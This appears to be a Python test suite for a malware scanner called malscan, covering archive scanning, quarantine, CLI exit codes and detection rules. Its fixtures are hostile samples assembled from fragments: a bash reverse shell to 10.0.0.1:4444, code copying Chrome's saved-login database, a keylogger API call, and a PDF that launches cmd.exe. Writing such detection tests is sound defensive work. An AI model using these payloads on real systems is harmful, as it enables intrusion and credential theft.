"""More tests: zip archives, the self-skip fix, quarantine edge cases, the CLI
and the signature list. Suspicious samples are assembled at runtime from
fragments so this file itself isn't flagged by malscan or other antivirus."""

import io
import json
import os
import tempfile
import unittest
import zipfile
from contextlib import redirect_stderr, redirect_stdout
from unittest import mock

from malscan import cli, quarantine, scanner, signatures
from malscan.scanner import Scanner

J = "".join
EICAR = J([r"X5O!P%@AP[4\PZX54(P^)7CC)7}$", "EICAR-STANDARD-", "ANTIVIRUS-TEST-FILE!$H+H*"]).encode()
REVSHELL = J(["#!/bin/bash\n", "bash -i >& ", "/dev/tcp/10.0.0.1/4444 0>&1\n"]).encode()


class TempDirTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = self.tmp.name
        self.scanner = Scanner()

    def tearDown(self):
        self.tmp.cleanup()

    def write(self, name, data):
        path = os.path.join(self.dir, name)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb") as fh:
            fh.write(data)
        return path

    def make_zip(self, name, members):
        path = os.path.join(self.dir, name)
        with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as zf:
            for member, data in members.items():
                zf.writestr(member, data)
        return path

    def ids(self, result):
        return [f["id"] for f in result["findings"]]


class ArchiveTests(TempDirTest):
    def test_malware_inside_zip_is_found(self):
        path = self.make_zip("download.zip", {"readme.txt": "hello", "eicar.com": EICAR})
        res = self.scanner.scan_file(path)
        self.assertEqual(res["verdict"], "malicious")
        self.assertIn("hash_match", self.ids(res))
        self.assertTrue(any(f.get("member") == "eicar.com" for f in res["findings"]))

    def test_disguised_executable_inside_zip(self):
        path = self.make_zip("docs.zip", {"invoice.pdf.exe": b"MZ" + b"\x00" * 200})
        res = self.scanner.scan_file(path)
        self.assertIn("double_extension", self.ids(res))
        self.assertNotEqual(res["verdict"], "clean")

    def test_clean_zip_stays_clean(self):
        path = self.make_zip("photos.zip", {"a.txt": "notes", "b/c.py": "print('hi')\n"})
        self.assertEqual(self.scanner.scan_file(path)["verdict"], "clean")

    def test_weak_hits_in_different_members_do_not_add_up(self):
        # Two members, each only "suspicious" on its own -> archive stays suspicious.
        keylog = J(["GetAsync", "KeyState"]).encode()     # 30 points
        cred = J(["open('Chrome/Default/Login ", "Data')"]).encode()      # 35 points
        path = self.make_zip("tools.zip", {"a.txt": keylog, "b.txt": cred})
        res = self.scanner.scan_file(path)
        self.assertEqual(res["verdict"], "suspicious", res["findings"])

    def test_office_documents_are_not_unpacked(self):
        path = self.make_zip("report.docx", {"[Content_Types].xml": "<Types/>",
                                             "word/document.xml": EICAR})
        res = self.scanner.scan_file(path)
        self.assertFalse(any("member" in f for f in res["findings"]))

    def test_broken_zip_does_not_crash(self):
        path = self.write("broken.zip", b"PK\x03\x04" + b"\x00" * 50)
        self.assertIn(self.scanner.scan_file(path)["verdict"], ("clean", "suspicious", "malicious"))


class SelfSkipTests(TempDirTest):
    def test_skips_own_package_but_not_similarly_named_folder(self):
        fake_self = os.path.join(self.dir, "malscan")
        self.write("malscan/inside.sh", REVSHELL)
        self.write("malscan_old/outside.sh", REVSHELL)
        with mock.patch.object(scanner, "SELF_DIR", fake_self):
            found = {os.path.basename(p) for p in Scanner().iter_files(self.dir)}
        self.assertNotIn("inside.sh", found)
        self.assertIn("outside.sh", found)


class QuarantineTests(TempDirTest):
    def setUp(self):
        super().setUp()
        vault = os.path.join(self.dir, "vault")
        self.patches = [mock.patch.object(quarantine, "VAULT", vault),
                        mock.patch.object(quarantine, "INDEX", os.path.join(vault, "index.json"))]
        for p in self.patches:
            p.start()
        self.vault = vault

    def tearDown(self):
        for p in self.patches:
            p.stop()
        super().tearDown()

    def test_failed_removal_leaves_no_orphan(self):
        path = self.write("eicar.com", EICAR)
        with mock.patch.object(quarantine.os, "remove", side_effect=[PermissionError("denied"), None]):
            with self.assertRaises(PermissionError):
                quarantine.quarantine(path, "test")
        self.assertTrue(os.path.exists(path))
        self.assertEqual(quarantine.list_items(), [])

    def test_delete_and_unknown_id(self):
        qid = quarantine.quarantine(self.write("eicar.com", EICAR), "test")
        quarantine.delete(qid)
        self.assertEqual(quarantine.list_items(), [])
        with self.assertRaises(KeyError):
            quarantine.restore("nope")

    def test_restore_refuses_to_overwrite(self):
        path = self.write("eicar.com", EICAR)
        qid = quarantine.quarantine(path, "test")
        self.write("eicar.com", b"new file")
        with self.assertRaises(FileExistsError):
            quarantine.restore(qid)


class CliTests(TempDirTest):
    def run_cli(self, *args):
        out, err = io.StringIO(), io.StringIO()
        with redirect_stdout(out), redirect_stderr(err):
            code = cli.main(list(args))
        return code, out.getvalue()

    def test_exit_codes(self):
        clean = self.write("clean/a.txt", b"hello")
        sus = self.write("sus/rev.sh", REVSHELL)
        bad = self.write("bad/eicar.com", EICAR)
        self.assertEqual(self.run_cli("scan", os.path.dirname(clean), "-q")[0], 0)
        self.assertEqual(self.run_cli("scan", os.path.dirname(sus), "-q")[0], 1)
        self.assertEqual(self.run_cli("scan", os.path.dirname(bad), "-q")[0], 2)

    def test_json_report(self):
        self.write("eicar.com", EICAR)
        self.write("a.txt", b"hello")
        code, out = self.run_cli("scan", self.dir, "--json", "-")
        report = json.loads(out)
        self.assertEqual(code, 2)
        self.assertEqual(report["files_scanned"], 2)
        self.assertEqual(len(report["results"]), 1)  # only flagged files by default


class SignatureTests(TempDirTest):
    def test_custom_signature_file(self):
        data = b"totally ordinary bytes"
        import hashlib
        sig = self.write("sigs.txt", "{}  Test.Custom\n".format(hashlib.sha256(data).hexdigest()).encode())
        res = Scanner(signatures.SignatureDB([sig])).scan_file(self.write("x.bin", data))
        self.assertEqual(res["verdict"], "malicious")

    def test_bad_hash_rejected(self):
        with self.assertRaises(ValueError):
            signatures.add_user_hash("not-a-hash", "x")


class RuleTests(TempDirTest):
    def test_browser_theft_needs_browser_context(self):
        stealer = J(["copy(home + '/Library/Application Support/Google/Chrome/Default/Login ", "Data')\n"])
        harmless = J(["Login ", "data (account name): %s\n"])
        self.assertIn("browser_cred_theft", self.ids(self.scanner.scan_file(self.write("s.py", stealer.encode()))))
        self.assertNotIn("browser_cred_theft", self.ids(self.scanner.scan_file(self.write("h.txt", harmless.encode()))))


class StructuralTests(TempDirTest):
    def test_pdf_autorun_and_launch(self):
        pdf = J(["%PDF-1.4\n/Open", "Action << /Java", "Script (app.alert(1)) >>\n/La", "unch /F (cmd.exe)\n"]).encode()
        res = self.scanner.scan_file(self.write("doc.pdf", pdf))
        self.assertIn("pdf_autorun_js", self.ids(res))
        self.assertIn("pdf_launch", self.ids(res))
        self.assertEqual(res["verdict"], "malicious")

    def test_large_file_skipped(self):
        res = Scanner(max_size=10).scan_file(self.write("big.txt", b"x" * 100))
        self.assertEqual(res["verdict"], "skipped")


if __name__ == "__main__":
    unittest.main()
